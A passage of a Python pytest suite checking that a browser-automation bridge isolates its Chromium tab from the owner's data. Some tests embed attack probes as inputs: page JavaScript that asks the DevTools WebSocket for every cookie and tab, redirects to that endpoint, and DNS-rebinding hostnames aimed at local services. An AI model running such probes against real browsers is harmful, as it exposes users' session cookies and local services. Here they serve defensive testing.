    listed = httpx.get(f"http://127.0.0.1:{port}/json/list", timeout=5.0).json()
    return {str(page["id"]) for page in listed if page.get("type") == "page"}


def _activate(user_home: Path, target: str) -> None:
    """What the owner's switch to a tab does: `Target.activateTarget` through the browser's developer endpoint."""
    port, path = (user_home / hostchrome.ACTIVE_PORT).read_text().split("\n")[:2]
    with connect(f"ws://127.0.0.1:{port}{path}", origin=None, **NO_PROXY) as owner:
        owner.send(json.dumps({"id": 1, "method": "Target.activateTarget", "params": {"targetId": target}}))
        owner.recv(timeout=5.0)


@pytest.mark.parametrize("kind", ["real_chrome", "windowed_chrome"])
def test_showing_the_bridges_tab_between_operations_or_after_off_wakes_nothing_in_the_real_chrome(
    home: Home, user_home: Path, service: tuple[int, int], request: pytest.FixtureRequest, kind: str
) -> None:
    """Review 1 pass 9 of #1044 at 866ff36, defect I, in real headless Chromium: a timer an operation planted was
    frozen, but `Target.activateTarget` on the bridge's tab - what the owner's switch to it does - woke it: at 866ff36
    its requests ran again, also to the owner's local service, outside every check. Now no page of a site is left in the
    tab between operations (`BLANK`): showing it wakes nothing, between operations and after `host off`; the next
    operation works on the kept address. The same in a windowed Chromium, where the tab is a window of its own
    (Review 1 pass 17 at 8dea77d, defect P)."""
    real_chrome = str(request.getfixturevalue(kind))
    port4, _ = service
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    target = str(json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"])
    planting = (
        "setInterval(() => { fetch('/tick?' + Date.now());"
        f" fetch('http://127.0.0.1:{port4}/woken').catch(() => null); }}, 100); 1"
    )
    assert operate(home, user_home, "host.browser.evaluate", {"expression": planting, "snapshot": False})["ok"] is True
    time.sleep(0.5)
    _Pages.ticks.clear()
    _Service.hits.clear()
    _activate(user_home, target)
    time.sleep(2.0)
    assert (len(_Pages.ticks), _Service.hits) == (0, [])
    # the next operation works on the kept address
    page = operate(home, user_home, "host.browser.snapshot", {})
    assert (page["url"], page["title"]) == (real_chrome, "Start")
    assert '- heading "Bridge test" [level=1]' in page["snapshot"]
    # after `host off` nothing of it is left to show
    operate(home, user_home, "host.browser.evaluate", {"expression": planting, "snapshot": False})
    assert hostchrome.close_all(home, {}, user_home) is True
    _Pages.ticks.clear()
    for page_id in _pages(user_home):
        _activate(user_home, page_id)
    time.sleep(2.0)
    assert (len(_Pages.ticks), _Service.hits) == (0, [])


def _stopped_ticking() -> bool:
    """The page's timer has stopped: no request to `/tick` in the next second (after one for the last request on the
    way)."""
    time.sleep(0.3)
    before = len(_Pages.ticks)
    time.sleep(1.0)
    return len(_Pages.ticks) == before


def _ticking(home: Home, user_home: Path, real_chrome: str) -> str:
    """The bridge's tab on the test page (its target ID); no tick yet."""
    _Pages.ticks.clear()
    assert operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})["ok"] is True
    target = str(json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"])
    assert target in _pages(user_home)
    return target


def test_off_ends_a_promise_that_never_settles_at_once_and_closes_the_real_tab(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """The owner's `host off` one second into an expression whose promise never settles ends the operation within
    about a `STEP` as `off`, not after `CALL_SECONDS` as `failed`; the bridge's tab is closed, so the timer the
    expression started stops (Review 1 of #1044 at ff31704, defect 1: at ff31704 it ended after 15.0 s as `failed`
    and the timer kept running in the tab)."""
    target = _ticking(home, user_home, real_chrome)
    switch = threading.Timer(1.0, lambda: hostgate.off_marker(home).touch(mode=0o600))
    switch.start()
    started = time.monotonic()
    try:
        reason = refused(
            home, user_home, "host.browser.evaluate", {"expression": TICKING}, watch=hostgate.OffWatch(home)
        )
    finally:
        switch.join()
    took = time.monotonic() - started
    assert (reason, took < 2.0) == ("off", True), took
    assert _Pages.ticks, "the expression's timer never ran"
    assert target not in _pages(user_home)
    assert _stopped_ticking()


def test_a_call_past_its_time_closes_the_real_tab(
    home: Home, user_home: Path, real_chrome: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A call that runs out of time ends `failed` and closes the bridge's tab: the timer it started stops."""
    target = _ticking(home, user_home, real_chrome)
    monkeypatch.setattr(hostchrome, "CALL_SECONDS", 1.0)
    started = time.monotonic()
    assert refused(home, user_home, "host.browser.evaluate", {"expression": TICKING}) == "failed"
    assert time.monotonic() - started < 3.0
    assert _Pages.ticks, "the expression's timer never ran"
    assert target not in _pages(user_home)
    assert _stopped_ticking()
    # the next operation works in a new tab of its own
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    assert page["ok"] is True
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"] != target


def _devtools_port(user_home: Path) -> int:
    return int((user_home / hostchrome.ACTIVE_PORT).read_text().split("\n")[0])


def _urls(user_home: Path) -> list[str]:
    """The addresses of the real Chromium's open tabs."""
    listed = httpx.get(f"http://127.0.0.1:{_devtools_port(user_home)}/json/list", timeout=5.0).json()
    return [str(page["url"]) for page in listed if page.get("type") == "page"]


def _bridge_url(home: Home, user_home: Path) -> str:
    """The address of the bridge's kept tab in the real Chromium (empty without one)."""
    target = json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"]
    listed = httpx.get(f"http://127.0.0.1:{_devtools_port(user_home)}/json/list", timeout=5.0).json()
    return next((str(page["url"]) for page in listed if page["id"] == target), "")


def _attack(user_home: Path) -> str:
    """The page's own script asks the browser's developer endpoint for every cookie and every tab (the reviewer's
    probe of Review 1 of #1044 at c68142f, defect 1): what it got, `error` or `timeout`."""
    lines = (user_home / hostchrome.ACTIVE_PORT).read_text().split("\n")
    socket_url = json.dumps(f"ws://127.0.0.1:{lines[0]}{lines[1]}")
    return (
        "new Promise((resolve) => { const out = []; let ws;"
        f" try {{ ws = new WebSocket({socket_url}); }} catch (error) {{ resolve('error ' + error); return; }}"
        " ws.onopen = () => { ws.send(JSON.stringify({id: 1, method: 'Storage.getCookies'}));"
        " ws.send(JSON.stringify({id: 2, method: 'Target.getTargets'})); };"
        " ws.onmessage = (event) => { out.push(event.data); if (out.length === 2) resolve(out.join(' ')); };"
        " ws.onerror = () => resolve('error'); setTimeout(() => resolve('timeout ' + out.join(' ')), 3000); })"
    )


def _no_secrets(home: Home, user_home: Path) -> None:
    """The page's script reaches neither the endpoint's WebSocket nor its HTTP list."""
    try:
        found = operate(home, user_home, "host.browser.evaluate", {"expression": _attack(user_home), "snapshot": False})
    except Unavailable as stopped:  # the WebSocket to this computer ended the operation (`violation`)
        found = {"value": "", "reason": stopped.reason}
    assert COOKIE not in found.get("value", ""), found
    assert "targetInfos" not in found.get("value", ""), found
    listed = f"fetch('http://127.0.0.1:{_devtools_port(user_home)}/json/list').then((r) => r.text(), (e) => 'error')"
    fetched = operate(home, user_home, "host.browser.evaluate", {"expression": listed, "snapshot": False})
    assert "webSocketDebuggerUrl" not in fetched.get("value", ""), fetched


def test_the_real_tab_never_reaches_the_browsers_own_endpoint(home: Home, user_home: Path, real_chrome: str) -> None:
    """Review 1 of #1044 at c68142f, defect 1, reproduced in real headless Chromium: at c68142f a `navigate` to
    `http://127.0.0.1:<port>/json/list` (or a `location` set by `evaluate`) put the bridge's tab at the endpoint's own
    origin, and the next `evaluate` read the `HttpOnly` cookie and every tab through the endpoint's WebSocket. Now the
    address is refused, the browser fails the tab's requests to it (a redirect, `location`, `fetch`), a tab moved there
    between operations is closed, and the page's script gets neither cookies nor tabs."""
    port = _devtools_port(user_home)
    assert operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})["ok"] is True
    devtools = f"http://127.0.0.1:{port}/json/list"
    # the page's own script moves the tab there: while the operation runs the browser fails the request (the tab shows
    # Chrome's error page under that address), and the next operation closes a tab found at that address
    moving = f"location.href = {json.dumps(devtools)}; new Promise((resolve) => setTimeout(resolve, 500))"
    with contextlib.suppress(Unavailable):  # the failed navigation ends the expression's page
        operate(home, user_home, "host.browser.evaluate", {"expression": moving, "snapshot": False})
    _no_secrets(home, user_home)
    assert not _bridge_url(home, user_home).startswith(f"http://127.0.0.1:{port}")
    plain = f"location.href = {json.dumps(devtools)}"
    operate(home, user_home, "host.browser.evaluate", {"expression": plain, "snapshot": False})
    time.sleep(1.0)
    _no_secrets(home, user_home)
    # a redirect of a page to the endpoint
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", "/redirect")})
    _no_secrets(home, user_home)
    assert not _bridge_url(home, user_home).startswith(f"http://127.0.0.1:{port}")
    # the address itself: a loopback host is refused before anything runs, the endpoint's port on any host as well
    assert refused(home, user_home, "host.browser.navigate", {"url": devtools}) == "invalid"
    mapped = operate(home, user_home, "host.browser.navigate", {"url": f"http://{HOST}:{port}/json/list"})
    assert (mapped["ok"], mapped["error"]) == (False, hostchrome.REFUSED_ADDRESS)
    _no_secrets(home, user_home)
    # the page moves itself there after the operation (no interception between operations): the next one closes it
    assert operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})["ok"] is True
    late = f"setTimeout(() => {{ location.href = {json.dumps(devtools)}; }}, 300); 1"
    operate(home, user_home, "host.browser.evaluate", {"expression": late, "snapshot": False})
    time.sleep(1.5)
    _no_secrets(home, user_home)
    assert not any(url.startswith(f"http://127.0.0.1:{port}") for url in _urls(user_home)), _urls(user_home)


def test_popups_of_the_real_tab_are_closed(home: Home, user_home: Path, real_chrome: str) -> None:
    """Review 1 of #1044 at c68142f, defect 2, reproduced in real headless Chromium: at c68142f a link with
    `target=_blank` clicked by the bridge, or `window.open` in an `evaluate` (run with a user gesture), opened a page
    that survived the operation, off and the tab's closing, signed in as the owner. Now every page the tab opened is
    closed after each operation, and `evaluate` opens none."""
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome})
    opened = operate(home, user_home, "host.browser.click", {"target": _ref(page["snapshot"], '- link "New window"')})
    assert opened["ok"] is True
    assert not any(url.endswith("/popup") for url in _urls(user_home)), _urls(user_home)
    switch = threading.Timer(1.0, lambda: hostgate.off_marker(home).touch(mode=0o600))
    switch.start()
    try:
        expression = "window.open('/popup'); new Promise(() => {})"
        reason = refused(
            home, user_home, "host.browser.evaluate", {"expression": expression}, watch=hostgate.OffWatch(home)
        )
    finally:
        switch.join()
    assert reason == "off"
    assert not any(url.endswith("/popup") for url in _urls(user_home)), _urls(user_home)


def _popups(user_home: Path) -> list[str]:
    return [url for url in _urls(user_home) if url.endswith("/popup")]


def test_no_page_code_runs_after_an_operation_in_the_real_chrome(home: Home, user_home: Path, real_chrome: str) -> None:
    """Review 1 pass 2 of #1044 at eb18f64, defect A, in real headless Chromium: at eb18f64 a click on a button whose
    handler calls `window.open` 2.5 s later opened a page after the operation, signed in, and a `setInterval` started
    by `evaluate` kept running in the bridge's tab after the operation and after `host off`. Now the tab is frozen
    after every operation and closed at `host off` (`close_all`): nothing runs on."""
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome})
    later = operate(home, user_home, "host.browser.click", {"target": _ref(page["snapshot"], '- button "Later"')})
    assert later["ok"] is True
    time.sleep(4.0)
    assert _popups(user_home) == []
    # the next operation wakes the page: its waiting timer may run then, and its popup is closed with that operation
    operate(home, user_home, "host.browser.snapshot", {})
    time.sleep(1.0)
    assert _popups(user_home) == []


def test_a_timer_of_the_page_stops_after_the_operation_and_at_off_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 1 pass 2 of #1044 at eb18f64, defect A: a `setInterval` started by `evaluate` stops with the operation
    (the frozen tab) and the tab is gone at `host off` (`close_all`)."""
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    _Pages.ticks.clear()
    # the expression settles only after two of the timer's requests were answered: the timer ran before the freeze
    ticking = (
        "new Promise((resolve) => { let answered = 0; setInterval(() => fetch('/tick?' + Date.now())"
        ".then(() => { answered += 1; if (answered === 2) resolve(1); }), 50); })"
    )
    assert operate(home, user_home, "host.browser.evaluate", {"expression": ticking, "snapshot": False})["ok"] is True
    assert len(_Pages.ticks) >= 2, "the timer never ran"
    assert _stopped_ticking()
    target = str(json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"])
    assert hostchrome.close_all(home, {}, user_home) is True  # host off
    assert target not in _pages(user_home)
    assert _stopped_ticking()


def test_names_of_this_computer_are_never_reached_by_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str, service: tuple[int, int]
) -> None:
    """Review 1 pass 2 of #1044 at eb18f64, defect B, in real headless Chromium: at eb18f64 `navigate` to
    `http://probe.test:<port>/` - a name that resolves to `127.0.0.1` - reached a local service of the owner. Now every
    request is paused and failed when its name resolves to this computer (IPv4 and IPv6), also a `fetch` of the page;
    a name the browser resolves to this computer although the system does not (`rebind.test`) is caught at its
    response: the operation fails and the tab is closed."""
    port4, port6 = service
    for host, port in (("probe.test", port4), ("probe6.test", port6)):
        found = operate(home, user_home, "host.browser.navigate", {"url": f"http://{host}:{port}/", "snapshot": False})
        assert found["ok"] is False, found
        assert "secret of this computer" not in json.dumps(found)
    assert _Service.hits == []
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    fetching = f"fetch('http://probe.test:{port4}/x').then((r) => r.text(), (e) => 'error')"
    fetched = operate(home, user_home, "host.browser.evaluate", {"expression": fetching, "snapshot": False})
    assert fetched["value"] == '"error"'
    assert _Service.hits == []
    target = str(json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"])
    url = f"http://rebind.test:{port4}/"
    assert refused(home, user_home, "host.browser.navigate", {"url": url}) == "failed"
    assert target not in _pages(user_home)
    assert not (home.path / hostchrome.TAB_FILE).exists()


def _attached(kind: str, target: str, url: str, waiting: bool) -> Json:
    info = {"targetId": target, "type": kind, "url": url}
    params = {"sessionId": "W-" + target, "targetInfo": info, "waitingForDebugger": waiting}
    return {"method": "Target.attachedToTarget", "params": params}


def responded(request: str, code: int | None, headers: Any = None) -> Json:
    """A document of the tab paused at its response (`code`), or one whose load failed (None)."""
    params: Json = {
        "requestId": request,
        "networkId": request,
        "request": {"url": "https://example.com/"},
        "resourceType": "Document",
    }
    if code is None:
        params["responseErrorReason"] = "Failed"
    else:
        params.update(responseStatusCode=code, responseHeaders=headers or [])
    return {"method": "Fetch.requestPaused", "params": params}


def test_the_tab_gets_no_worker_its_frames_get_the_checks_and_the_owners_workers_are_let_go_of(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 1 pass 4 of #1044 at ee5bd9b, defects C and D: every document of the tab is fulfilled with `NO_WORKERS`
    (a redirect or a failed load goes on as it is, a body that cannot be read fails the document); a frame in a process
    of its own gets the tab's checks before it runs, a dedicated worker its paused requests; a shared or service worker
    the tab connects to is let go of untouched - the bridge closes no worker; the attaches of the bridge itself are no
    frame."""
    headers = [
        {"name": "Content-Type", "value": "text/html"},
        {"name": "Content-Length", "value": "31"},
        {"name": "Content-Encoding", "value": "gzip"},
        {"name": "Content-Security-Policy", "value": "script-src 'self'"},
        {"name": "Permissions-Policy", "value": "camera=*"},
        "odd",
    ]
    chrome.network = [
        responded("D1", 200, headers),
        responded("D2", 302),
        responded("D3", None),
        *[{"method": "Network.loadingFinished", "params": {"requestId": ended}} for ended in ("D2", "D3")],
        responded("D4", 200, "odd"),
        _attached("iframe", "F1", "https://ads.example/", True),
        _attached("worker", "W1", "https://example.com/w.js", True),
        _attached("shared_worker", "SH1", "https://mail.example/s.js", True),
        _attached("service_worker", "SV1", "https://mail.example/sw.js", False),
        {"method": "Target.attachedToTarget", "params": {"targetInfo": "odd", "sessionId": "W-X"}},
    ]
    # the bridge's own attach to its tab comes without a session: no frame, and no page to let go of
    chrome.after = {"Page.navigate": [{**_attached("page", "T1", "https://b.example/", False), "sessionId": None}]}
    assert operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})["ok"] is True
    auto = [call for call in chrome.calls if call["method"] == "Target.setAutoAttach"]
    assert (auto[0]["params"], auto[0].get("sessionId")) == (hostchrome.CHILD, "S-T1")
    fulfilled = [call["params"] for call in chrome.calls if call["method"] == "Fetch.fulfillRequest"]
    assert [found["requestId"] for found in fulfilled] == ["D1", "D4"]
    assert fulfilled[0]["responseCode"] == 200
    assert fulfilled[0]["responseHeaders"] == [
        {"name": "Content-Type", "value": "text/html"},
        {"name": "Content-Security-Policy", "value": "script-src 'self'"},
        {"name": "Content-Security-Policy", "value": "worker-src 'none'; connect-src http: https: data: blob:"},
        {"name": "Permissions-Policy", "value": hostchrome.NO_CAPTURE},  # the site's own one replaced
    ]
    assert base64.b64decode(fulfilled[0]["body"]) == b"<html><body>page</body></html>"
    continued = [call["params"]["requestId"] for call in chrome.calls if call["method"] == "Fetch.continueRequest"]
    assert {"D2", "D3"} <= set(continued)
    children = [
        (call["method"], call.get("sessionId"))
        for call in chrome.calls
        if (call.get("sessionId") or "").startswith("W-")
    ]
    assert children == [
        ("Fetch.enable", "W-F1"),
        ("Network.enable", "W-F1"),
        ("Network.setBypassServiceWorker", "W-F1"),
        ("Page.enable", "W-F1"),
        ("Page.addScriptToEvaluateOnNewDocument", "W-F1"),  # `REFUSE_JS`
        ("Page.addScriptToEvaluateOnNewDocument", "W-F1"),  # `PEERS_JS`
        ("Target.setAutoAttach", "W-F1"),
        ("Runtime.runIfWaitingForDebugger", "W-F1"),
        ("Fetch.enable", "W-W1"),
        ("Network.enable", "W-W1"),
        ("Runtime.runIfWaitingForDebugger", "W-W1"),
        ("Runtime.runIfWaitingForDebugger", "W-SH1"),
        ("Runtime.runIfWaitingForDebugger", "W-SV1"),
        ("Runtime.runIfWaitingForDebugger", "W-X"),
        ("Runtime.evaluate", "W-F1"),  # the frame's peer connections closed at the end (`_settle`)
    ]
    let_go = [call["params"] for call in chrome.calls if call["method"] == "Target.detachFromTarget"]
    assert let_go == [{"sessionId": "W-SH1"}, {"sessionId": "W-SV1"}]
    assert "Target.closeTarget" not in chrome.methods()  # no worker is closed
    # a body that cannot be read: the document fails, never shown without the policy
    chrome.calls.clear()
    chrome.network = [responded("D5", 200), responded("D6", 200)]
    chrome.body = None
    operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})
    assert [call["params"] for call in chrome.calls if call["method"] == "Fetch.failRequest"] == [
        {"requestId": "D5", "errorReason": "Failed"},
        {"requestId": "D6", "errorReason": "Failed"},
    ]
    chrome.body = b"<p>x</p>"
    chrome.network = [responded("D7", 200)]
    operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})
    last = [call["params"] for call in chrome.calls if call["method"] == "Fetch.fulfillRequest"][-1]
    assert (last["requestId"], base64.b64decode(last["body"])) == ("D7", b"<p>x</p>")


def _sent(chrome: FakeChrome, method: str) -> list[Json]:
    return [call["params"] for call in chrome.calls if call["method"] == method]


def test_a_document_is_read_in_bounded_parts_and_one_past_the_bound_is_failed(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Review 1 pass 5 of #1044 at 0f275f9, defect E: a document's body is read as a stream in `CHUNK` parts, never as
    one answer; one past `MAX_DOCUMENT` - by its `Content-Length` before any of it is read, or once its parts pass the
    bound - is failed and its stream closed; one at the bound is fulfilled; a part that does not read fails it too."""
    monkeypatch.setattr(hostchrome, "MAX_DOCUMENT", 10)
    monkeypatch.setattr(hostchrome, "CHUNK", 4)
    chrome.body = b"0123456789A"
    chrome.network = [
        responded("D1", 200, [{"name": "Content-Length", "value": "11"}]),
        responded("D2", 200, [{"name": "content-length", "value": "²"}, "odd"]),
    ]
    operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})
    assert [found["requestId"] for found in _sent(chrome, "Fetch.takeResponseBodyAsStream")] == ["D2"]
    assert _sent(chrome, "IO.read") == [{"handle": "ST1", "size": 4}] * 3
    assert _sent(chrome, "IO.close") == [{"handle": "ST1"}]
    assert _sent(chrome, "Fetch.failRequest") == [
        {"requestId": "D1", "errorReason": "Failed"},
        {"requestId": "D2", "errorReason": "Failed"},
    ]
    assert _sent(chrome, "Fetch.fulfillRequest") == []
    # at the bound, its parts as text: fulfilled, the stream closed
    chrome.calls.clear()
    chrome.body, chrome.encoded = b"0123456789", False
    chrome.network = [responded("D3", 200, [{"name": "Content-Length", "value": "10"}])]
    operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})
    assert _sent(chrome, "IO.close") == [{"handle": "ST2"}]
    assert [base64.b64decode(found["body"]) for found in _sent(chrome, "Fetch.fulfillRequest")] == [b"0123456789"]
    # parts that do not read: no data, data that is no base64, an empty stream
    for odd in ({"data": 5}, {"data": "%%%", "base64Encoded": True}):
        chrome.calls.clear()
        chrome.body = odd
        chrome.network = [responded("D4", 200)]
        operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})
        assert _sent(chrome, "Fetch.failRequest") == [{"requestId": "D4", "errorReason": "Failed"}]
        assert len(_sent(chrome, "IO.close")) == 1
    chrome.calls.clear()
    monkeypatch.setattr(chrome, "take", lambda: {"stream": ""})
    chrome.network = [responded("D5", 200)]
    operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})
    assert _sent(chrome, "Fetch.failRequest") == [{"requestId": "D5", "errorReason": "Failed"}]
    assert _sent(chrome, "IO.close") == []


def _page_attached(target: str, opener: str | None, waiting: bool) -> Json:
    """A page the browser attached through the bridge's `POPUPS` (no session of the bridge's above it)."""
    info: Json = {"targetId": target, "type": "page", "url": ""}
    if opener is not None:
        info["openerId"] = opener
    params = {"sessionId": "B-" + target, "targetInfo": info, "waitingForDebugger": waiting}
    return {"method": "Target.attachedToTarget", "params": params, "sessionId": None}


def test_every_new_page_the_tab_opens_is_closed_before_it_runs_and_the_owners_pages_run_on(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 1 pass 5 of #1044 at 0f275f9, defect F: while an operation runs every new page of the browser is attached
    paused (`POPUPS`, before the tab wakes); one the tab or one of its frames opened is closed while it waits; the
    owner's pages - new ones, and those there were - run on and are let go of; the bridge's own tab is left as it is."""
    chrome.after = {
        "Page.navigate": [
            {**_attached("iframe", "F1", "https://ads.example/", True), "sessionId": "S-T1"},  # a frame of the tab
            _page_attached("P1", "T1", True),  # the tab's popup (`target=_blank`, `noopener`, `window.open`)
            _page_attached("P2", "F1", True),  # a popup of the tab's frame
            _page_attached("O1", "OWNER", True),  # a page the owner's tab opened meanwhile
            _page_attached("O2", None, True),  # a page the owner opened (no opener)
            _page_attached("OWNER", None, False),  # a page there was
            _page_attached("T1", None, False),  # the bridge's own tab
            {**_page_attached("X", None, False), "params": {"targetInfo": "odd", "sessionId": "B-X"}},
        ]
    }
    assert operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})["ok"] is True
    auto = [call for call in chrome.calls if call["method"] == "Target.setAutoAttach" and "sessionId" not in call]
    assert [call["params"] for call in auto] == [hostchrome.POPUPS]
    assert chrome.calls.index(auto[0]) < chrome.methods().index("Page.setWebLifecycleState")  # before the tab wakes
    assert _sent(chrome, "Target.closeTarget") == [{"targetId": "P1"}, {"targetId": "P2"}]
    resumed = [str(call.get("sessionId")) for call in chrome.calls if call["method"].startswith("Runtime.runIf")]
    assert [found for found in resumed if found.startswith("B-")] == ["B-O1", "B-O2"]
    assert _sent(chrome, "Target.detachFromTarget") == [
        {"sessionId": "B-O1"},
        {"sessionId": "B-O2"},
        {"sessionId": "B-OWNER"},
        {"sessionId": "B-X"},
    ]


def test_a_connection_lost_during_an_operation_fails_closed(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    """Review 1 pass 5 of #1044 at 0f275f9, defect E: when the connection ends while an operation uses it, the browser
    lets go of what the bridge held; the bridge connects again at once and closes its tab and its popups before anything
    else, forgets the tab, and unregisters through a blank tab of its own the registrations that appeared."""
    operate(home, user_home, "host.browser.snapshot", {})
    owner = {"registrationId": "1", "scopeURL": "https://example.com/owner/", "isDeleted": False}
    made = {"registrationId": "3", "scopeURL": "https://example.com/", "isDeleted": False}
    enabled: list[int] = []

    def registrations() -> list[Json]:  # what the browser reports to each connection that enables the domain
        enabled.append(1)
        found = [owner] if len(enabled) == 1 else [owner, made]
        return [{"method": "ServiceWorker.workerRegistrationUpdated", "params": {"registrations": found}}]

    chrome.after = {"ServiceWorker.enable": registrations}
    chrome.targets.append({"targetId": "P1", "type": "page", "url": "https://a.example/", "openerId": "T1"})
    chrome.paused = ["https://example.com/"]
    chrome.loaded = ["CLOSE"]  # the connection ends while the bridge waits for the page
    chrome.calls.clear()
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    after = chrome.calls[chrome.methods().index("Page.navigate") + 1 :]
    assert [(call["method"], call.get("params", {}).get("targetId")) for call in after] == [
        ("Target.closeTarget", "T1"),
        ("Target.getTargets", None),
        ("Target.closeTarget", "P1"),
        ("Target.createTarget", None),
        ("Target.attachToTarget", "T3"),
        ("ServiceWorker.enable", None),
        ("Target.getTargets", None),
        ("ServiceWorker.unregister", None),
        ("Target.closeTarget", "T3"),
    ]
    assert after[-2]["params"] == {"scopeURL": "https://example.com/"}
    assert not (home.path / hostchrome.TAB_FILE).exists()
    # lost before the registrations were counted: the tab is closed, nothing is unregistered
    operate(home, user_home, "host.browser.snapshot", {})
    chrome.close = {"ServiceWorker.enable"}
    chrome.calls.clear()
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    after = chrome.calls[chrome.methods().index("ServiceWorker.enable") + 1 :]
    assert [(call["method"], call.get("params", {}).get("targetId")) for call in after] == [
        ("Target.closeTarget", "T4"),
        ("Target.getTargets", None),
    ]


def test_recovering_from_a_lost_connection_ends_when_the_browser_does_not_answer(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """`recover` never waits on a browser that is gone or refuses: no connection, a blank tab it cannot open or
    attach to (that one is closed again)."""
    lost: Any = SimpleNamespace(counted=True, origins={"https://example.com"}, before=set())

    def refusing(url: str, **options: Any) -> Any:
        raise OSError("gone")

    hostchrome.recover(lost, chrome.url, home, refusing)
    assert chrome.calls == []
    chrome.errors = {"Target.createTarget": {"code": -32000, "message": "no"}}
    hostchrome.recover(lost, chrome.url, home)
    assert chrome.methods() == ["Target.createTarget"]
    chrome.calls.clear()
    chrome.errors = {"Target.attachToTarget": {"code": -32000, "message": "no"}}
    hostchrome.recover(lost, chrome.url, home)
    assert chrome.methods() == ["Target.createTarget", "Target.attachToTarget", "Target.closeTarget"]


def _document(request: str, *, stage: str = "request") -> Json:
    """A document request of the tab paused at its request (or at its response with `stage` `response`)."""
    params: Json = {
        "requestId": request,
        "networkId": request,
        "request": {"url": "https://example.com/next"},
        "resourceType": "Document",
    }
    if stage == "response":
        params.update(responseStatusCode=200, responseHeaders=[])
    return {"method": "Fetch.requestPaused", "params": params}


def test_the_end_of_an_operation_settles_the_tabs_navigations_or_closes_the_tab(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 2 of #1044 at 2eb6f0d, defect 1: at the end of an operation every document request is failed, the
    page's peers are closed, the page frozen and its loading stopped, and the bridge waits for the navigations it let
    through; one still in flight after `END_SECONDS`, or a step the browser refuses, closes the tab."""
    operate(home, user_home, "host.browser.snapshot", {})
    # a navigation let through during the operation (here while the kept tab is read), failed at its response as the
    # operation ends; a new one then is failed at its request
    chrome.calls.clear()
    chrome.after = {
        "Page.getFrameTree": [_document("N1")],
        "Page.stopLoading": [_document("N1", stage="response"), _document("N2")],
    }
    operate(home, user_home, "host.browser.snapshot", {})
    steps = ("Page.setWebLifecycleState", "Page.stopLoading")
    assert [call["method"] for call in chrome.calls if call["method"] in steps] == [
        "Page.setWebLifecycleState",
        "Page.setWebLifecycleState",
        "Page.stopLoading",
    ]
    assert _sent(chrome, "Fetch.failRequest") == [
        {"requestId": "N1", "errorReason": "Aborted"},
        {"requestId": "N2", "errorReason": "BlockedByClient"},
    ]
    assert "Target.closeTarget" not in chrome.methods()
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text()) == {"target": "T1"}
    # a navigation that neither answers nor ends: the tab is closed instead of frozen and let go of
    chrome.after = {"Page.getFrameTree": [_document("N3")]}
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert _sent(chrome, "Target.closeTarget") == [{"targetId": "T1"}]
    assert not (home.path / hostchrome.TAB_FILE).exists()
    # one that ends (here failed) settles
    chrome.after = {}
    operate(home, user_home, "host.browser.snapshot", {})
    chrome.after = {
        "Page.getFrameTree": [_document("N4")],
        "Page.stopLoading": [{"method": "Network.loadingFailed", "params": {"requestId": "N4"}}],
    }
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert "Target.closeTarget" not in chrome.methods()
    assert (home.path / hostchrome.TAB_FILE).exists()
    # a step the browser refuses: closed
    chrome.after = {}
    chrome.errors = {"Page.stopLoading": {"code": -32000, "message": "no"}}
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert len(_sent(chrome, "Target.closeTarget")) == 1
    assert not (home.path / hostchrome.TAB_FILE).exists()


def _request(request: str, kind: str = "Fetch", *, network: Any = None) -> Json:
    """A request of the tab other than a document, paused at its request."""
    params: Json = {
        "requestId": request,
        "networkId": request if network is None else network,
        "request": {"url": "https://example.com/data"},
        "resourceType": kind,
    }
    return {"method": "Fetch.requestPaused", "params": params}


def test_requests_kept_alive_beyond_the_page_are_refused_and_every_request_let_through_is_waited_for(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 2 of #1044 at aab3c99, defect 1: a beacon, a hyperlink's `ping`, a policy's report, a prefetch and a
    request of the type `Other` (by the paused type, or by the type `Network` reported first) are failed at their
    request; every other request the bridge let through is waited for at the end of the operation until it is answered
    or ends - one that does not within `END_SECONDS` closes the tab; one of a frame that is gone is no longer reported
    and not waited for; a request after the end is failed."""
    operate(home, user_home, "host.browser.snapshot", {})
    chrome.calls.clear()
